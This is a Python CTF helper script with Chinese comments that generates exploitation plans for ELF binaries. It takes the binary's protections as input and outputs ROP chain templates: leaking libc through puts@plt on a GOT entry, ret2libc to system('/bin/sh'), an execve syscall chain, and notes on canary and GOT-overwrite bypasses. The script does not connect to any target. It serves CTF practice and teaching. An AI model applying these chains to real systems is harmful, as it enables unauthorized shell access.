#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""pie_leak_plan.py — PIE / libc 泄露链规划：按保护（PIE、libc、RELRO、Canary）给出 stage1 泄露链模板与公式（CTFkit · Pwn 原创 · 第 20 轮）

拿到 ELF 先跑 elf_checksec，然后就要规划「怎么泄露地址 → 怎么 getshell」。
本工具不连目标：按 --pie/--libc/--relro/--canary 生成 stage1（泄露 libc/ELF 基址）的 ROP 链槽位模板、
stage2 的 ret2libc 公式（libc_base = leak - libc.symbols[...]）、需要准备的 gadget 列表，以及各保护下的注意点。

用法示例：
    python scripts/pwn/pie_leak_plan.py --pie on --libc on --relro partial --canary on --leak-func puts
    python scripts/pwn/pie_leak_plan.py --pie off --relro full --json
"""
import argparse
import json
import sys


def main():
    ap = argparse.ArgumentParser(description="PIE/libc 泄露链规划：按保护组合给出 stage1 泄露链模板与地址计算公式",
                                 epilog="示例: pie_leak_plan.py --pie on --libc on --relro partial --canary on --json")
    ap.add_argument("--pie", default="on", choices=["on", "off"])
    ap.add_argument("--libc", default="on", choices=["on", "off"], help="是否要靠泄露 libc 地址（远端 libc 与本地不同也选 on）")
    ap.add_argument("--relro", default="partial", choices=["full", "partial", "no"])
    ap.add_argument("--canary", default="off", choices=["on", "off"])
    ap.add_argument("--leak-func", default="puts", choices=["puts", "printf", "write"], help="用哪个函数泄露 GOT（默认 puts）")
    ap.add_argument("--got-symbol", default="", help="要泄露哪个符号的 GOT（默认同 --leak-func）")
    ap.add_argument("--json", action="store_true")
    a = ap.parse_args()
    sym = a.got_symbol.strip() or a.leak_func
    stages = []
    notes = []

    if a.canary == "on":
        notes.append("栈保护（Canary）开：普通栈溢出会先撞 canary（首字节为 \\x00）；需要先泄露 canary（格式化串 / 溢出读 / fork 暴力爆破 → canary_bruteforce），或改走 fmt 写 / 堆题路线")

    # stage1：泄露
    chain = ["pop rdi; ret", "%s@got 的地址（填 %s 的 GOT 条目）" % (sym, sym), "%s@plt" % a.leak_func, "回到 main（或再次进入漏洞函数）"]
    if a.libc == "on":
        if a.pie == "on":
            notes.append("PIE 开：符号地址是运行时随机化的，但 ELF 内偏移固定（elf.symbols['%s@plt'] 这种不行，要用 elf.plt['%s'] + 基址）；第一次泄露得到 %s 的真实地址 → libc_base = leak - libc.symbols['%s']" % (a.leak_func, a.leak_func, sym, sym))
        else:
            notes.append("PIE 关：%s@plt / %s@got 地址固定，直接写进链即可" % (a.leak_func, sym))
        formulas = {
            "libc_base": "leak - libc.symbols['%s']" % sym,
            "system": "libc_base + libc.symbols['system']",
            "binsh": "libc_base + next(libc.search(b'/bin/sh'))",
            "one_gadget": "libc_base + <one_gadget 偏移>（注意栈/寄存器约束）",
        }
        stages.append({"name": "stage1_leak_libc", "chain": chain,
                       "steps": ["rdi = %s@got（GOT 里存的是 libc 的 %s 真实地址）" % (sym, sym),
                                 "调用 %s@plt → 把 GOT 内容当字符串打印出来" % a.leak_func,
                                 "解析输出最后一行拿泄露值（64 位通常 6 字节，补 \\x00 到 8 字节）",
                                 "返回 main 重新触发漏洞，带 stage2"]})
        stages.append({"name": "stage2_ret2libc", "chain": ["ret（对齐）", "pop rdi; ret", "binsh 地址", "system 地址", "可选：exit"],
                       "steps": ["libc_base = leak - libc.symbols['%s']" % sym,
                                 "system = libc_base + libc.symbols['system']；binsh = libc_base + next(libc.search(b'/bin/sh'))",
                                 "若用 one_gadget：逐个试 libc_base + off，注意 [rsp+0x??]==NULL 约束",
                                 "栈对齐：如果 system 里 movaps 崩了，链头加一个 ret（详见 stack_align）"]})
        gadgets = ["pop rdi; ret", "ret（栈对齐用）"]
    else:
        notes.append("没有 libc（静态/无 libc 题）：可用 syscall; ret + 写内存的 ROP 链（SROP → srop_template，或 ret2csu → ret2csu）")
        stages.append({"name": "stage1_syscall_chain", "chain": ["pop rdi; ret", "/bin/sh 地址", "pop rsi; ret", "0", "pop rdx; ret", "0", "pop rax; ret", "59", "syscall; ret"],
                       "steps": ["用可写段（bss）当 /bin/sh 字符串存储", "rax=59 execve，rdi=binsh，rsi=rdx=0", "若没有 pop rax 用 SROP（srop_template）"]})
        formulas = {}
        gadgets = ["pop rdi; ret", "pop rsi; ret", "pop rdx; ret", "pop rax; ret / syscall; ret"]

    if a.relro == "full":
        notes.append("RELRO full：GOT 只读，不能改 GOT；泄露照做，写内存要写到 bss 并要求溢出可控指针/任意写")
    elif a.relro == "partial":
        notes.append("RELRO partial：GOT 可写，泄露拿到 libc 后也可以（格式串/任意写）改 GOT 直接调 system")
    else:
        notes.append("RELRO no：GOT 可写且无延迟绑定保护，泄露 + 改 GOT 最直接")

    log = ["[PIE/libc 泄露链规划] pie=%s libc=%s relro=%s canary=%s leak=%s(sym=%s)" % (a.pie, a.libc, a.relro, a.canary, a.leak_func, sym)]
    for st in stages:
        log.append("  [%s]" % st["name"])
        for i, c in enumerate(st["chain"]):
            log.append("    slot %d: %s" % (i, c))
        for s in st["steps"]:
            log.append("    - " + s)
    for n in notes:
        log.append("  [注意] " + n)
    payload = {"ok": True, "pie": a.pie, "libc": a.libc, "relro": a.relro, "canary": a.canary,
               "leak_func": a.leak_func, "got_symbol": sym, "stages": stages, "formulas": formulas,
               "gadgets_needed": gadgets, "notes": notes}
    print(json.dumps(payload, ensure_ascii=False, indent=1) if a.json else "\n".join(log))
    return 0


if __name__ == "__main__":
    sys.exit(main())